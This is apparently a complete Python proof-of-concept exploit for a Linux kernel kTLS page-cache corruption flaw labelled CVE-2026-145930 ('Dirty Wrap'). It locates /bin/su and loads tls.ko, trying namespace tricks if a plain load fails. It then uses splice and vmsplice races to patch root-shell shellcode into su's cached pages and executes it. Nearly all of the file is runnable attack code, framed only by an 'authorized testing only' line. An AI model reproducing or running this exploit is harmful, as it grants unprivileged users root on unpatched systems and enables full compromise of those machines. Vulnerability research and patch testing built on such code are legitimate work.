#!/usr/bin/env python3
"""
Dirty Wrap - CVE-2026-145930
Page-cache corruption in the Linux kernel kTLS module (net/tls).

Overwrites the page-cache copy of a root-owned setuid binary (/bin/su) with
shellcode (setuid(0) + execve("/bin/sh")) by abusing sk_msg_clone()'s
copy-cursor handling on the software-kTLS send path. The file on disk is never
modified; only its cached pages are, until eviction, drop_caches or reboot.

Original research and exploit: Juan Agustin Niccolini (agus.red/DirtyWrap).
This version: single-file PoC with runtime tls.ko loading and su discovery,
tested on Ubuntu 24.04 and Debian 13. MIT license.

Authorized testing only.
"""
import ctypes
import errno
import os
import socket
import subprocess
import sys
import threading

SPDX_LICENSE = "MIT"

# Linux ABI constants
SOL_TCP = 6
TCP_ULP = 31
SOL_TLS = 282
TLS_TX = 1
MSG_MORE = 0x8000
MSG_DONTWAIT = 0x40
SPLICE_F_MORE = 4

# TLS 1.2, AES-GCM-128, zero key/iv/salt/seq. The record is corrupted on
# purpose, so the crypto material never matters.
TLS_CRYPTO_INFO = b"\x03\x03\x33" + bytes(37)

# x86-64 shellcode: setuid(0); execve("/bin/sh", ["/bin/sh", NULL], NULL).
PAYLOAD = bytes.fromhex(
    "31ff"                  # xor edi, edi
    "6a69" "58"             # push 0x69 ; pop rax   (__NR_setuid)
    "0f05"                  # syscall               -> setuid(0)
    "31d2"                  # xor edx, edx
    "52"                    # push rdx              (string terminator)
    "48b82f62696e2f736800"  # movabs rax, "/bin/sh\0"
    "50"                    # push rax
    "4889e7"                # mov rdi, rsp
    "52"                    # push rdx              (argv NULL)
    "57"                    # push rdi              (argv[0])
    "4889e6"                # mov rsi, rsp
    "6a3b" "58"             # push 0x3b ; pop rax   (__NR_execve)
    "0f05"                  # syscall               -> execve("/bin/sh")
)

TARGET_CANDIDATES = ("/bin/su", "/usr/bin/su")


def die(msg):
    print(f"[!] {msg}", file=sys.stderr)
    sys.exit(1)


def find_target():
    override = os.environ.get("SU_TARGET")
    if override:
        if not os.path.exists(override):
            die(f"SU_TARGET does not exist: {override}")
        target = override
    else:
        target = next((p for p in TARGET_CANDIDATES if os.path.exists(p)), None)
        if target is None:
            die("no su binary found (%s)" % ", ".join(TARGET_CANDIDATES))
    real = os.path.realpath(target)
    if os.path.basename(real).startswith("busybox"):
        die(f"{target} resolves to busybox ({real}); refusing to patch a shared applet binary")
    return target


def tls_available():
    probe = socket.socket()
    try:
        probe.bind(("", 0))
        probe.connect(probe.getsockname())
        probe.setsockopt(SOL_TCP, TCP_ULP, b"tls")
        return True
    except OSError:
        return False
    finally:
        probe.close()


def tls_loaded():
    try:
        with open("/proc/modules") as f:
            if any(line.split()[0] == "tls" for line in f):
                return True
    except OSError:
        pass
    return tls_available()


def ensure_tls():
    """Return True once TCP_ULP="tls" is usable, loading tls.ko if needed."""
    if tls_available():
        return True
    routes = [
        ["modprobe", "tls"],
        ["aa-exec", "-p", "rpm", "unshare", "-Urn", "ip", "link", "add", "x", "type", "bond"],
        ["unshare", "-Urn", "ip", "link", "add", "x", "type", "bond"],
    ]
    for cmd in routes:
        try:
            subprocess.run(cmd, stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL, timeout=10)
        except (OSError, subprocess.TimeoutExpired):
            continue
        if tls_available():
            return True
    return False


def tls_diagnosis():
    lines = ["kTLS (tls.ko) is not available."]
    lines.append("  tls loaded          : %s" % tls_loaded())
    try:
        with open("/proc/sys/kernel/unprivileged_userns_clone") as f:
            lines.append("  unprivileged_userns : %s" % f.read().strip())
    except OSError:
        pass
    lines.append("  fix: load tls.ko (sudo modprobe tls) or use a kernel with CONFIG_TLS=m")
    return "\n".join(lines)


def main():
    target = find_target()
    uid = os.getuid()

    sys.setswitchinterval(1e-6)
    libc = ctypes.CDLL(None, use_errno=True)
    _splice = libc.splice
    _vmsplice = libc.vmsplice

    def splice(*args):
        rc = _splice(*args)
        if rc < 0:
            err = ctypes.get_errno()
            raise OSError(err, os.strerror(err) + " (splice)")
        return rc

    def vmsplice(*args):
        rc = _vmsplice(*args)
        if rc < 0:
            err = ctypes.get_errno()
            raise OSError(err, os.strerror(err) + " (vmsplice)")
        return rc

    try:
        fd = os.open(target, os.O_RDONLY)
    except OSError as e:
        die(f"cannot open {target}: {e}")

    # e_entry at offset 24 in the ELF64 header; for PIE binaries this equals
    # the file offset of the first instruction.
    entry_off = int.from_bytes(os.pread(fd, 8, 24), "little")
    print(f"[*] target={target} uid={uid} e_entry=0x{entry_off:x}")

    sock = socket.socket()
    sock.bind(("", 0))
    sock.connect(sock.getsockname())
    sock_fd = sock.fileno()

    if not ensure_tls():
        die(tls_diagnosis())
    try:
        sock.setsockopt(SOL_TCP, TCP_ULP, b"tls")
        sock.setsockopt(SOL_TLS, TLS_TX, TLS_CRYPTO_INFO)
    except OSError as e:
        die(f"kTLS setup failed: {e}\n{tls_diagnosis()}")

    pipe_r, pipe_w = os.pipe()
    sp_a, sp_b = socket.socketpair()
    sp_b_fd = sp_b.fileno()

    gadget_buf = ctypes.create_string_buffer(4096)
    gadget_iov = (ctypes.c_void_p * 2)(ctypes.addressof(gadget_buf), 1)

    step = [0]
    payload_box = [b"\x90"]

    def race_sender():
        while True:
            if step[0] == 1:
                sock.send(payload_box[0][:1], MSG_MORE)
                step[0] = 2
            elif step[0] == 3:
                sock.send(payload_box[0], MSG_MORE)
                step[0] = 4

    threading.Thread(target=race_sender, daemon=True).start()

    def first_wrong_byte():
        cur = os.pread(fd, len(PAYLOAD), entry_off)
        return next((i for i in range(len(PAYLOAD)) if cur[i] != PAYLOAD[i]), -1)

    deterministic = True
    pos = first_wrong_byte()
    while pos >= 0:
        n = min(len(PAYLOAD) - pos, 4096 - (entry_off + pos) % 4096)

        if deterministic:
            try:
                os.lseek(fd, entry_off + pos, 0)
                splice(fd, 0, pipe_w, 0, n, 0)
                splice(pipe_r, 0, sock_fd, 0, n, SPLICE_F_MORE)
                sp_a.send(16 * b"C")
                splice(sp_b_fd, 0, pipe_w, 0, 16, 0)
                splice(pipe_r, 0, sock_fd, 0, 16, SPLICE_F_MORE)
                sock.send(PAYLOAD[pos:pos + n], MSG_MORE)
            except OSError as e:
                if e.errno in (errno.ENOSYS, errno.EINVAL, errno.EOPNOTSUPP):
                    deterministic = False
                else:
                    raise
        if not deterministic:
            n = min(n, 15)
            filler = 16 - n
            payload_box[0] = b"\x90" + PAYLOAD[pos:pos + n]
            step[0] = 1
            guard = 0
            while step[0] != 2:
                guard += 1
                if guard > 10_000_000:
                    die("race route blocked: helper thread did not respond")
            sp_a.send(filler * b"C")
            os.lseek(fd, entry_off + pos, 0)
            splice(fd, 0, pipe_w, 0, n, 0)
            splice(sp_b_fd, 0, pipe_w, 0, filler, 0)
            vmsplice(pipe_w, gadget_iov, 1, 0)
            step[0] = 3
            splice(pipe_r, 0, sock_fd, 0, n + filler + 1, 0)
            guard = 0
            while step[0] != 4:
                guard += 1
                if guard > 10_000_000:
                    die("race route blocked: helper thread did not respond")
            step[0] = 0

        sock.send(b"Z")
        try:
            sock.recv(1 << 20, MSG_DONTWAIT)
        except OSError:
            pass

        nxt = first_wrong_byte()
        if deterministic and nxt == pos:
            deterministic = False
        pos = nxt

    print(f"[+] {target} page cache patched ({len(PAYLOAD)} bytes at 0x{entry_off:x})")
    print("[+] launching setuid su -> root shell")
    try:
        os.execl(target, target)
    except OSError as e:
        die(f"exec {target} failed: {e}")


if __name__ == "__main__":
    main()
